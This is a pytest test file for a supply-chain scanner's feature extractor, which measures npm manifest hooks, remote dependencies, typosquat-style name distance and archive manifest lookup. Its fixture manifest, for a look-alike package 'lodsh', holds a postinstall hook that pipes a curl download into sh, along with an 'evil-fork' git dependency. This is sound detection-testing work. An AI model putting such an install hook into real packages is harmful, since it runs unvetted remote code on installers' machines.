"""Measure-only manifest features on a recorded row: present for a fixture manifest, and the shipped schema id unchanged."""

from __future__ import annotations

import json
import sys

import pytest

from support import ROOT as REPO

sys.path.insert(0, str(REPO / "bench" / "tools"))

from measure_features import Incomplete, MeasureFeatures, Shallowest

from cordon_scanner.decide.feature_schema import FeatureSchema

MANIFEST = {
    "name": "lodsh",
    "version": "1.0.0",
    "main": "index.js",
    "bin": {"lodsh": "bin/cli.js", "lodsh-x": "bin/x.js"},
    "exports": {".": "./index.js", "./util": "./util.js", "import": "./index.mjs"},
    "scripts": {
        "postinstall": "node setup.js && curl -s https://example.test/x | sh",
        "preinstall": "NODE_ENV=1 sh ./pre.sh",
        "test": "jest",
    },
    "dependencies": {
        "left-pad": "^1.3.0",
        "evil-fork": "git+https://example.test/evil.git",
        "tool": "owner/tool#v2",
    },
    "devDependencies": {"jest": "^29.0.0", "local": "file:../local"},
    "peerDependencies": {"react": ">=17"},
    "optionalDependencies": {"fsevents": "~2.3.0"},
}


class Fixture:
    @staticmethod
    def of(manifest=MANIFEST, **given):
        return MeasureFeatures.manifest(json.dumps(manifest).encode(), **given)


class TestEachFeatureIsPresentOnTheRow:
    def test_the_lifecycle_scripts_and_the_programs_each_runs(self) -> None:
        features = Fixture.of()
        assert sorted(features["hooks"]) == ["postinstall", "preinstall"]
        assert features["hooks"]["postinstall"] == ["curl", "node", "sh"]
        assert features["hooks"]["preinstall"] == ["sh"]
        assert features["hook_programs"] == ["curl", "node", "sh"]

    def test_only_a_program_name_is_kept_never_an_argument_a_path_or_a_url(self) -> None:
        text = str(Fixture.of())
        assert "example.test" not in text and "setup.js" not in text and "pre.sh" not in text

    def test_the_count_of_each_dependency_kind_and_the_total(self) -> None:
        features = Fixture.of()
        assert features["dependency_counts"] == {
            "dependencies": 3,
            "devDependencies": 2,
            "peerDependencies": 1,
            "optionalDependencies": 1,
        }
        assert features["dependency_total"] == 7

    def test_dependencies_that_name_a_git_repository_a_url_a_file_or_an_owner_and_repo_are_counted_apart(
        self,
    ) -> None:
        assert Fixture.of()["remote_dependencies"] == 3

    def test_a_registry_range_is_not_a_remote_dependency(self) -> None:
        manifest = {
            "name": "x",
            "dependencies": {
                "a": "^1.0.0",
                "b": "~2.1",
                "c": "*",
                "d": "1.2.3",
                "e": ">=1 <2",
                "f": "latest",
            },
        }
        assert Fixture.of(manifest)["remote_dependencies"] == 0

    def test_the_name_distance_to_the_nearest_popular_package(self) -> None:
        assert Fixture.of(popular=["lodash", "react", "express"])["name_distance_to_popular"] == 1

    def test_a_popular_package_is_not_at_a_distance_from_itself(self) -> None:
        manifest = {"name": "lodash"}
        assert Fixture.of(manifest, popular=["lodash"])["name_distance_to_popular"] is None
        assert Fixture.of(manifest, popular=["lodash", "lodahs"])["name_distance_to_popular"] == 2

    def test_unused_and_unknown_dependencies_are_counted_when_the_names_are_given(self) -> None:
        features = Fixture.of(
            imported=["left-pad"], known=["left-pad", "jest", "react", "fsevents", "tool"]
        )
        assert features["unused_dependencies"] == 2
        assert features["unknown_dependencies"] == 2

    def test_without_the_names_given_they_are_not_stated_rather_than_guessed(self) -> None:
        features = Fixture.of()
        assert "unused_dependencies" not in features and "unknown_dependencies" not in features
        assert "name_distance_to_popular" not in features

    def test_the_layout_of_bin_and_exports(self) -> None:
        features = Fixture.of()
        assert features["bin"] == {"shape": "map", "count": 2} and features["main"] is True
        assert features["exports"] == {"shape": "map", "entries": 2, "conditions": 1}

    def test_the_other_shapes_of_bin_and_exports(self) -> None:
        assert Fixture.of({"bin": "cli.js", "exports": "./i.js"})["bin"] == {
            "shape": "string",
            "count": 1,
        }
        assert Fixture.of({"exports": ["./a.js", "./b.js"]})["exports"] == {
            "shape": "list",
            "entries": 2,
            "conditions": 0,
        }
        none = Fixture.of({"name": "x"})
        assert (
            none["bin"] == {"shape": "none", "count": 0}
            and none["exports"]["shape"] == "none"
            and none["main"] is False
        )


class TestWhatIsNotAManifest:
    @pytest.mark.parametrize("data", [b"", b"not json", b"[1, 2]", b"null", b'"text"'])
    def test_bytes_that_are_not_an_object_give_no_features(self, data: bytes) -> None:
        assert MeasureFeatures.manifest(data) == {}

    def test_a_manifest_nested_past_the_readers_limit_gives_no_features_and_never_raises(
        self,
    ) -> None:
        deep = b'{"a":' * 5000 + b"1" + b"}" * 5000
        assert isinstance(MeasureFeatures.manifest(deep), dict)

    def test_the_row_has_an_empty_manifest_object_when_there_is_no_manifest(self) -> None:
        assert MeasureFeatures.row(None) == {"manifest": {}}

    def test_the_row_carries_the_manifest_features_under_measure(self) -> None:
        assert (
            MeasureFeatures.row(json.dumps(MANIFEST).encode())["manifest"]["dependency_total"] == 7
        )


class TestTheProgramsOfACommandLine:
    @pytest.mark.parametrize(
        "command,programs",
        [
            ("node a.js", ["node"]),
            ("node a.js && sh b.sh | tee out", ["node", "sh", "tee"]),
            ("A=1 B=2 python3 -m pip install x", ["python3"]),
            ("./run.sh", []),
            ("/usr/bin/curl x", []),
            ("echo hi; rm -rf x || true", ["echo", "rm", "true"]),
            ("", []),
        ],
    )
    def test_the_first_word_of_each_segment_when_it_is_a_program_name(
        self, command: str, programs: list[str]
    ) -> None:
        assert MeasureFeatures.programs(command) == programs


class TestEditDistance:
    @pytest.mark.parametrize(
        "a,b,d",
        [
            ("", "", 0),
            ("abc", "abc", 0),
            ("abc", "", 3),
            ("kitten", "sitting", 3),
            ("lodsh", "lodash", 1),
        ],
    )
    def test_known_distances(self, a: str, b: str, d: int) -> None:
        assert MeasureFeatures.distance(a, b) == d


class TestTheShippedSchemaIsUntouched:
    def test_the_schema_id_is_the_one_the_pinned_models_were_fitted_on(self) -> None:
        assert FeatureSchema.current() == "fs1-7e81bff59a9cc09a"

    def test_the_new_module_is_not_part_of_what_the_id_hashes(self) -> None:
        assert all("measure_features" not in path for path, _ in FeatureSchema.EXTRACTOR)


class TestFindingTheManifestOfAnUnpackedPackage:
    @staticmethod
    def write(root, relative: str, manifest: dict) -> None:
        path = root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(manifest), encoding="utf-8")

    def test_the_manifest_nearest_the_root_is_read(self, tmp_path) -> None:
        self.write(tmp_path, "package/sub/package.json", {"name": "deep"})
        self.write(tmp_path, "package/package.json", {"name": "top"})
        assert json.loads(Shallowest.read(tmp_path))["name"] == "top"

    def test_one_inside_node_modules_is_never_the_packages_own(self, tmp_path) -> None:
        self.write(tmp_path, "node_modules/x/package.json", {"name": "vendored"})
        assert Shallowest.read(tmp_path) is None

    def test_a_package_with_no_manifest_gives_none_and_an_empty_measure_object(
        self, tmp_path
    ) -> None:
        assert Shallowest.read(tmp_path) is None
        assert MeasureFeatures.row(Shallowest.read(tmp_path)) == {"manifest": {}}

    def test_a_manifest_over_the_size_limit_is_not_read(self, tmp_path) -> None:
        (tmp_path / "package.json").write_bytes(b" " * (Shallowest.LIMIT + 1))
        assert Shallowest.read(tmp_path) is None

    def test_a_manifest_below_the_depth_limit_is_not_read(self, tmp_path) -> None:
        self.write(tmp_path, "a/b/c/d/e/package.json", {"name": "far"})
        assert Shallowest.read(tmp_path) is None


class TestWhatTheScanCouldNotFinish:
    def test_each_crossed_limit_is_counted_by_its_rule(self) -> None:
        found = Incomplete.of(
            [
                "OPERATIONAL.ARCHIVE.REJECTED",
                "SUSPECT.X.001",
                "OPERATIONAL.ARCHIVE.REJECTED",
                "OPERATIONAL.SCAN.TIMEOUT",
            ],
            False,
        )
        assert found == {
            "content_complete": False,
            "crossed": {"OPERATIONAL.ARCHIVE.REJECTED": 2, "OPERATIONAL.SCAN.TIMEOUT": 1},
            "crossed_total": 3,
        }

    def test_a_scan_that_read_everything_records_none_crossed(self) -> None:
        assert Incomplete.of(["SUSPECT.X.001"], True) == {
            "content_complete": True,
            "crossed": {},
            "crossed_total": 0,
        }

    def test_only_rule_ids_and_counts_are_kept(self) -> None:
        assert set(Incomplete.of(["OPERATIONAL.SCAN.LIMIT"], False)) == {
            "content_complete",
            "crossed",
            "crossed_total",
        }


class TestFindingTheManifestInAnArchive:
    @staticmethod
    def tar(path, members: dict[str, bytes], mode: str = "w:gz") -> None:
        import io
        import tarfile

        with tarfile.open(path, mode) as archive:
            for name, data in members.items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))

    def test_a_tarball_of_a_published_package_gives_its_manifest(self, tmp_path) -> None:
        path = tmp_path / "p.tgz"
        self.tar(
            path,
            {
                "package/package.json": b'{"name": "top"}',
                "package/lib/package.json": b'{"name": "deep"}',
            },
        )
        assert json.loads(Shallowest.read(path))["name"] == "top"

    def test_the_shallowest_manifest_is_taken_when_the_deep_one_comes_first(self, tmp_path) -> None:
        path = tmp_path / "p.tar"
        self.tar(
            path,
            {"a/b/package.json": b'{"name": "deep"}', "a/package.json": b'{"name": "top"}'},
            mode="w",
        )
        assert json.loads(Shallowest.read(path))["name"] == "top"

    def test_one_under_node_modules_is_not_the_packages_own(self, tmp_path) -> None:
        path = tmp_path / "p.tgz"
        self.tar(path, {"package/node_modules/x/package.json": b"{}"})
        assert Shallowest.read(path) is None

    def test_a_zip_gives_its_manifest(self, tmp_path) -> None:
        import zipfile

        path = tmp_path / "p.zip"
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("pkg/package.json", '{"name": "zipped"}')
        assert json.loads(Shallowest.read(path))["name"] == "zipped"

    def test_a_file_that_is_no_archive_and_a_broken_archive_give_none(self, tmp_path) -> None:
        plain = tmp_path / "plain.bin"
        plain.write_bytes(b"not an archive")
        broken = tmp_path / "broken.tgz"
        broken.write_bytes(b"\x1f\x8b" + b"\x00" * 20)
        assert Shallowest.read(plain) is None and Shallowest.read(broken) is None

    def test_a_member_over_the_size_limit_is_not_read(self, tmp_path) -> None:
        path = tmp_path / "p.tgz"
        self.tar(path, {"package/package.json": b" " * (Shallowest.LIMIT + 1)})
        assert Shallowest.read(path) is None
